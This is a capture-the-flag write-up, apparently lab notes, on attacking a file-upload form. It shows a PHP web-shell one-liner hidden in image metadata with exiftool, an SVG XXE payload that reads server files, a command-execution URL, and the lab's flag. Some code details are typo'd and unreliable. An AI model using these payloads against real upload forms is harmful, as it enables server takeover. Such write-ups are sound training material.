---
order: 9
---

![[Pasted image 20261218230634.png]]


ok, we have file upload feature and we want to exploit it to get the flag at root directory

### steps

1 - we want to what blacklisted extensions

2- and if there are whitelisted extensions

3- check also if there is mime type validation

4- directory that has our file uploaded 

5- visit our file uploaded to ensure that our payload executed


let's start...


we tried to upload <span style="color: red; font-weight:bold;">shell.php</span> but got 

```
Extension not allowed
```

what if <span style="color: red; font-weight:bold;">shell.phar</span> 

```
Only images allowed
```

ok, now we knew that <span style="color: red; font-weight:bold;">phar</span> extension is not blacklisted extension.

we can use reverse double extension like <span style="color: red; font-weight:bold;">shell.phar.jpg</span> 


![[Screenshot_2026-12-18_16_34_16.png]]






it worked.

now, we want to embed php malicious code like 
```php
<?php system($_REQUEST('cmd')); ?>
```

![[Screenshot_2026-12-18_16_35_40.png]]





Now, the matter related to mime type, we'll try to append our payload to some bytes of real jpg

![[new.jpg]]


not accepted

I spent too much time trying to bypass this, then I tried to embed my payload with image file meta data

I used this 

```bash
exiftool -Comment='<?php system($_REQUEST("cmd")); ?>' shell.phar.jpg
```

We can upload the file now, but there is another problem !!!! where we can find our uploaded file ?

I tried to make directory enumeration but got nothing, then I tried to exploit form file input display and upload svg image, it uploaded successfully and this was unexpected for me, so now we can try <span style="color: red; font-weight:bold;">XXE</span> to get file content, I tried to upload this


```php
<?xml version="10" encoding="UTF-8" ?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php"> ]>
<svg>&xxe;</svg>
```


![[Screenshot_2026-12-18_16_59_10.png]]


now we have upload.php file content base64 encoded, we can make this to decode

![[Screenshot_2026-12-18_17_01_48.png]]





ok, target dir is <span style="color: red; font-weight:bold;">./user_feedback_submissions/</span>, then back-end workflow renames our uploaded file to <span style="color: red; font-weight:bold;">date('ymd')_ORIGINAL-NAME</span>, <span style="color: lightgreen; font-weight:bold;">try to search about date function workflow</span> 

now we can visit our uploaded file 

```url
https://TARGET_IP/contact/user_feedback_submissions/621219_shell.phar.jpg?cmd=ls%20/
```



![[Screenshot_2026-12-18_15_31_19.png]]



![[Screenshot_2026-12-18_15_31_45.png]]




the answer is: <span style="color:yellow; font-size:20px;">HTB{m4573r1ng_upl04d_3xpl0174710n}</span> 













